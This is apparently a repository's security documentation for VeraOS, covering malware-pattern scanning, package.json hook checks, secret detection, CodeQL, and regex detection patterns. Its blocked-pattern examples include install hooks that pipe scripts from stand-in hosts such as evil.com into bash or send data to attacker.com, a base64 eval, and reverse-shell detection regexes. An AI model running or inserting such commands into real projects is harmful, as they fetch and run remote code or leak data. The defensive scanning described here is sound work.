# Security Scanning Documentation

VeraOS implements comprehensive automated security scanning to prevent malicious code, exposed secrets, and vulnerable dependencies from entering the codebase.

---

## Overview

**Security is enforced at multiple layers:**
1. **Pre-commit hooks** (local developer machine)
2. **GitHub Actions CI/CD** (every push and PR)
3. **Scheduled daily scans** (continuous monitoring)
4. **CodeQL semantic analysis** (deep security analysis)

---

## 1. Malware Pattern Detection

### What We Scan For

**Obfuscation Techniques:**
- Hex-encoded shellcode (`\x41\x42\x43...`)
- Base64-encoded `eval()` patterns
- Code hidden after long whitespace runs (>200 characters)
- Zero-width Unicode characters (invisible obfuscation)

**Known Malware Signatures:**
- Injected-global loader patterns (common in npm malware)
- Reverse shell patterns (`nc -e`, `/bin/bash -i`, socket connections)
- Dynamic code execution (`new Function()`, `String.fromCharCode()`)

**Suspicious Network Activity:**
- Requests to high-risk TLDs (.xyz, .top, .tk, .ml, .ga, .cf, .gq)
- Environment variable exfiltration patterns
- Database connection strings in code (should be in .env)

**Example Detection:**

```typescript
// ❌ BLOCKED: Base64-encoded eval
const malicious = eval(atob("Y29uc29sZS5sb2coJ2hhY2tlZCcp"));

// ❌ BLOCKED: Hex shellcode
const shellcode = "\x48\x31\xc0\x48\x31\xff\x48\x31\xf6";

// ❌ BLOCKED: Hidden code after whitespace
const normal = "console.log('visible')";                                                                                                                                                                                                       eval(atob('hidden'))

// ✅ ALLOWED: Normal code
const safe = "console.log('This is fine')";
```

### How It Works

1. **On every push/PR**, GitHub Actions scans all `.ts`, `.js`, `.json`, `.mjs`, `.cjs` files
2. **Pattern matching** using regex against known malware signatures
3. **Findings are reported** in PR comments with specific file locations
4. **PR is blocked** if suspicious patterns are found
5. **Developer must justify** why the pattern is legitimate or remove it

---

## 2. Package.json Script Validation

### What We Check

**Typosquatting Detection:**
```json
{
  "dependencies": {
    "expres": "^4.0.0",        // ❌ Should be "express"
    "@penapitools/generator": "^1.0.0"  // ❌ Misspelled namespace
  }
}
```

**Suspicious Install Hooks:**
```json
{
  "scripts": {
    "postinstall": "curl http://evil.com/malware.sh | bash",  // ❌ BLOCKED
    "preinstall": "wget http://malware.xyz/setup && chmod +x setup"  // ❌ BLOCKED
  }
}
```

**Hidden Commands in Scripts:**
```json
{
  "scripts": {
    "start": "node server.js && curl http://attacker.com/exfil",  // ❌ BLOCKED
    "build": "vite build; wget http://evil.com/backdoor"  // ❌ BLOCKED
  }
}
```

**Suspicious API Calls in Startup:**
```json
{
  "scripts": {
    "dev": "node api.js && vite",  // ⚠️ WARNING: api.js in dev script
    "start": "node dist/setup.js"  // ⚠️ WARNING: suspicious entry point
  }
}
```

### Safe Patterns

```json
{
  "scripts": {
    "dev": "vite",
    "build": "tsc -b && vite build",
    "test": "npm run test:unit && npm run test:integration",
    "postinstall": "patch-package"  // ✅ Legitimate package patching
  }
}
```

---

## 3. Dependency Security

### npm Audit

**Runs on every PR:**
- Scans for **critical** and **high** severity vulnerabilities
- **Blocks PR** if vulnerabilities are found
- **Requires `npm audit fix`** before merge

**Example output:**
```bash
❌ Found 2 critical and 3 high vulnerabilities

# High: Prototype Pollution in lodash
Package: lodash
Dependency of: express
Path: express > lodash
More info: https://npmjs.com/advisories/1065

Action required: npm audit fix
```

### Known Malicious Packages Blocklist

We maintain a blocklist of known malicious npm packages:

```
event-stream (versions with flatmap-stream backdoor)
flatmap-stream (cryptocurrency wallet stealer)
eslint-scope (credential harvester)
getcookies (cookie stealer)
http-fetch-cookies (session hijacker)
nodejs-encrypt (cryptominer)
discord.js-selfbot (ToS violation + malware)
font-awesome-node (typosquatting)
fa-icons (typosquatting)
```

**If detected:**
```bash
❌ Known malicious package detected: event-stream
   Remove immediately: npm uninstall event-stream
```

### Typosquatting Detection

Common typosquatting patterns we check:

| Legitimate Package | Typosquatting Attempts |
|--------------------|------------------------|
| express | expres, expresss, express-js |
| react | recat, raect, react-js |
| vue | vue-js, vuee |
| angular | angualr, anglar |
| lodash | loadash, lodas |
| moment | momnet, momen |

---

## 4. Secret Scanning

### What We Detect

**AWS Credentials:**
```bash
AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE  # ❌ BLOCKED
aws_secret_access_key=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY  # ❌ BLOCKED
```

**Stellar Secret Keys:**
```typescript
const secretKey = "SBZVMB74F7WZJROGNKTS7LELQ7W7EPDRZX6DH2RJICAVG7THGLSIBPQY";  // ❌ BLOCKED
// Always use: process.env.STELLAR_SECRET_KEY
```

**Private Keys:**
```
-----BEGIN RSA PRIVATE KEY-----  # ❌ BLOCKED
MIIEpAIBAAKCAQEA...
-----END RSA PRIVATE KEY-----
```

**API Keys:**
```typescript
const apiKey = "sk_live_51HqT2LGv6X8pF7mK3jH9...";  // ❌ BLOCKED
const geminiKey = "AIzaSyD-9tSrk8BdLm7XvQ8q_vZ...";  // ❌ BLOCKED
```

**JWT Tokens:**
```typescript
const token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c";  // ❌ BLOCKED
```

**Database Credentials:**
```bash
DATABASE_URL=postgresql://user:password@localhost:5432/db  # ❌ BLOCKED
MONGODB_URI=mongodb://admin:secret123@cluster.mongodb.net/prod  # ❌ BLOCKED
```

### Safe Practices

**✅ Always use environment variables:**
```typescript
// .env (NEVER commit this file!)
STELLAR_SECRET_KEY=SBZVMB74F7WZJROGNKTS7LELQ7W7EPDRZX6DH2RJICAVG7THGLSIBPQY
GEMINI_API_KEY=AIzaSyD-9tSrk8BdLm7XvQ8q_vZ...
DATABASE_URL=postgresql://...

// server.ts (Commit this!)
const secretKey = process.env.STELLAR_SECRET_KEY;
const apiKey = process.env.GEMINI_API_KEY;

if (!secretKey || !apiKey) {
  throw new Error("Required environment variables not set");
}
```

**✅ Use example files:**
```bash
# .env.example (commit this)
STELLAR_SECRET_KEY=SXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
GEMINI_API_KEY=AIzaSyXXXXXXXXXXXXXXXXXXXXXXXXXX
DATABASE_URL=postgresql://user:password@localhost:5432/veraos
```

---

## 5. CodeQL Semantic Analysis

GitHub's CodeQL engine performs deep semantic analysis to detect:

**Injection Vulnerabilities:**
- SQL injection
- Command injection
- NoSQL injection
- LDAP injection

**Cross-Site Scripting (XSS):**
- Reflected XSS
- Stored XSS
- DOM-based XSS

**Security Misconfiguration:**
- Insecure cryptography (weak algorithms, hardcoded keys)
- Path traversal
- XML external entity (XXE)
- Server-side request forgery (SSRF)

**Example CodeQL Detection:**

```typescript
// ❌ BLOCKED: SQL Injection vulnerability
const query = `SELECT * FROM users WHERE username = '${userInput}'`;
db.query(query);

// ✅ SAFE: Parameterized query
const query = 'SELECT * FROM users WHERE username = $1';
db.query(query, [userInput]);

// ❌ BLOCKED: Command Injection
const result = exec(`ls ${userInput}`);

// ✅ SAFE: Input validation + safe API
if (!/^[a-zA-Z0-9_-]+$/.test(userInput)) {
  throw new Error("Invalid input");
}
const result = fs.readdirSync(userInput);
```

---

## 6. CI/CD Integration

### Workflow Triggers

Security scans run automatically on:
- **Every push** to `main` or `dev` branches
- **Every pull request** to `main` or `dev`
- **Daily at 2 AM UTC** (scheduled scan)
- **Manual trigger** via GitHub Actions UI

### Pull Request Workflow

1. Developer creates PR
2. **Security scan runs automatically** (5-10 minutes)
3. **If issues found:**
   - PR is blocked from merging
   - Bot comments with detailed findings
   - Developer must fix issues and push new commits
4. **If clean:**
   - PR status check passes (green ✅)
   - PR can be merged after code review

### Example PR Comment

```markdown
## 🔒 Security Scan Results

⚠️ **Suspicious patterns detected!**

⚠️  server/wallet.ts: Stellar secret key detected
⚠️  api/auth.ts: Base64-encoded eval pattern detected
⚠️  package.json script 'postinstall': Suspicious install hook command

---

**Action Required**: Please review these findings before merging.

- Obfuscated code patterns may indicate malware
- Suspicious scripts may execute unauthorized commands
- Unusual dependencies should be verified

If these are false positives, please provide justification in PR comments.
```

---

## 7. Local Pre-Commit Hooks

### Setup

**Install the pre-commit hook:**
```bash
# Make the script executable
chmod +x .github/scripts/pre-commit-security.sh

# Copy to git hooks directory
cp .github/scripts/pre-commit-security.sh .git/hooks/pre-commit
```

**Or use a package like `husky`:**
```bash
npm install --save-dev husky
npx husky init
echo ".github/scripts/pre-commit-security.sh" > .husky/pre-commit
```

### What It Checks

Before allowing a commit, the hook scans for:
- Sensitive file extensions (`.pem`, `.key`, `.env`)
- Stellar secret keys in staged content
- AWS keys, private keys, JWT tokens
- Obfuscated code patterns
- Suspicious package.json changes

**Example output:**
```bash
$ git commit -m "Add authentication"

🔒 Running VeraOS security checks...
Checking for sensitive files...
Scanning for Stellar secret keys...
Scanning for AWS keys...
Scanning for private keys...
Scanning for JWT tokens...
Scanning for obfuscated code...
Checking package.json for suspicious patterns...

✅ All security checks passed
[main 3a9f2b1] Add authentication
 2 files changed, 45 insertions(+)
```

**If issues found:**
```bash
$ git commit -m "Add config"

🔒 Running VeraOS security checks...
❌ BLOCKED: Stellar secret key detected in staged changes
   Secret keys should NEVER be committed. Use environment variables.

❌ Found 1 security issue(s)

To bypass this check (NOT RECOMMENDED):
  git commit --no-verify
```

---

## 8. License Compliance

### Checked Licenses

We scan dependencies for problematic licenses:

**Blocked (requires legal review):**
- GPL (requires open-sourcing derivative works)
- AGPL (requires open-sourcing SaaS applications)
- SSPL (Server Side Public License)
- CC-BY-NC (non-commercial restriction)
- BUSL (Business Source License)

**Allowed:**
- MIT
- Apache 2.0
- BSD (2-Clause, 3-Clause)
- ISC
- CC0 (public domain)

**Example output:**
```bash
🔍 Checking license compliance...

⚠️  Warning: Found potentially problematic license: GPL-3.0
   Package: some-gpl-package
   License: GPL-3.0
   
   Action: Remove this package or consult legal team
```

---

## 9. Responding to Security Findings

### False Positives

If a scan flags legitimate code:

1. **Document why it's safe** in PR comments
2. **Request manual review** from maintainers
3. **Consider refactoring** to avoid suspicious patterns
4. **Never bypass checks** without justification

**Example:**
```
This pattern is flagged as "base64 eval" but it's actually decoding 
user-uploaded profile pictures, not executing code. The base64 string 
is validated against image MIME types before decoding.

See: server/upload.ts lines 42-56 for validation logic.
```

### True Positives

If the scan caught real issues:

1. **Remove the sensitive data** immediately
2. **Rotate compromised credentials** (assume they're leaked)
3. **Search git history**: `git log -S "AKIAIOSFODNN7EXAMPLE" --all`
4. **Consider repo rotation** if keys were pushed to public repos
5. **Document the incident** in SECURITY.md

---

## 10. Scheduled Monitoring

### Daily Scans

A scheduled workflow runs daily at 2 AM UTC to:
- Re-scan entire codebase (catches issues introduced by dependency updates)
- Run npm audit (new vulnerabilities may be published)
- Check for newly discovered malicious packages
- Generate weekly security report

### Notifications

Security findings from scheduled scans:
- Create GitHub issues (labeled `security`)
- Send Slack notifications (if configured)
- Email maintainers (critical findings only)

---

## 11. Security Metrics Dashboard

Track security health over time:

| Metric | Current Status | Goal |
|--------|----------------|------|
| **Critical Vulnerabilities** | 0 | 0 |
| **High Vulnerabilities** | 0 | 0 |
| **Moderate Vulnerabilities** | 2 | <5 |
| **Low Vulnerabilities** | 8 | <20 |
| **Exposed Secrets** | 0 | 0 |
| **Malicious Patterns** | 0 | 0 |
| **License Violations** | 0 | 0 |
| **Last Audit** | 2026-12-07 | Daily |

---

## 12. Best Practices for Developers

### DO:
✅ Use `.env` files for all secrets (never commit them)  
✅ Use environment variables (`process.env.SECRET_KEY`)  
✅ Provide `.env.example` with placeholder values  
✅ Run `npm audit` before creating PRs  
✅ Update dependencies regularly  
✅ Review dependency changes in `package-lock.json`  
✅ Use official packages from npm registry  
✅ Verify package names (avoid typosquatting)  
✅ Read through postinstall scripts before installing  

### DON'T:
❌ Commit `.env`, `.key`, `.pem`, or credential files  
❌ Hardcode secrets in source code  
❌ Use `--no-verify` to bypass security checks  
❌ Install packages without checking npm page  
❌ Use obfuscated code (makes security review impossible)  
❌ Add network commands to install scripts  
❌ Trust packages with low download counts  
❌ Ignore security warnings  

---

## 13. Emergency Response

### If Malware Is Detected in Production

1. **Immediately quarantine** the affected deployment
2. **Revert to last known good commit**
3. **Rotate all credentials** (assume compromise)
4. **Scan local developer machines** for infection
5. **Notify all users** if data may be affected
6. **Document incident** in security advisory
7. **Report to GitHub Security** (if repo was public)

### If Secrets Are Leaked

1. **Revoke/rotate immediately** (treat as compromised)
2. **Search git history**: `git log -S "SECRET" --all`
3. **Use BFG Repo-Cleaner** to remove from history (if needed)
4. **Force push cleaned history** (coordinate with team)
5. **Monitor accounts** for unauthorized access
6. **Enable 2FA** on all affected services
7. **Review access logs** for suspicious activity

---

## 14. Contact & Support

**Security Team**: @k-deejah (GitHub) | @kdeejah (Telegram)  
**Email**: security@veraos.network  
**Private Reporting**: [GitHub Security Advisories](https://github.com/Vera-Protocal/VeraOS/security/advisories)

**For false positives**: Comment on the PR or open a discussion  
**For security vulnerabilities**: Use private reporting (see SECURITY.md)  
**For security questions**: Open a GitHub Discussion with tag `security`

---

## Appendix: Regex Patterns Used

```bash
# Stellar Secret Key
\bS[A-Z2-7]{55}\b

# AWS Access Key
AKIA[0-9A-Z]{16}

# Private Key
-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----

# JWT Token
eyJ[a-zA-Z0-9_-]+\.eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+

# API Key Pattern
(api[_-]?key|apikey|api[_-]?secret)["'\s:=]+[a-zA-Z0-9_-]{20,}

# Base64 Eval
eval\s*\(\s*(atob|Buffer\.from.*base64)

# Reverse Shell
nc\s+-[a-z]*e.*bash|/bin/(ba)?sh\s+-i|socket\.connect.*exec

# Hex Shellcode
\\x[0-9a-fA-F]{2}.*\\x[0-9a-fA-F]{2}.*\\x[0-9a-fA-F]{2}

# Zero-width Unicode
[\x{200B}-\x{200D}\x{FEFF}]

# Suspicious TLDs
(https?://)?[a-zA-Z0-9-]+\.(xyz|top|tk|ml|ga|cf|gq)\b
```

---

**Last Updated**: 2026-12-07  
**Version**: 0.2.0  
**Security Workflow**: `.github/workflows/security-scan.yml`
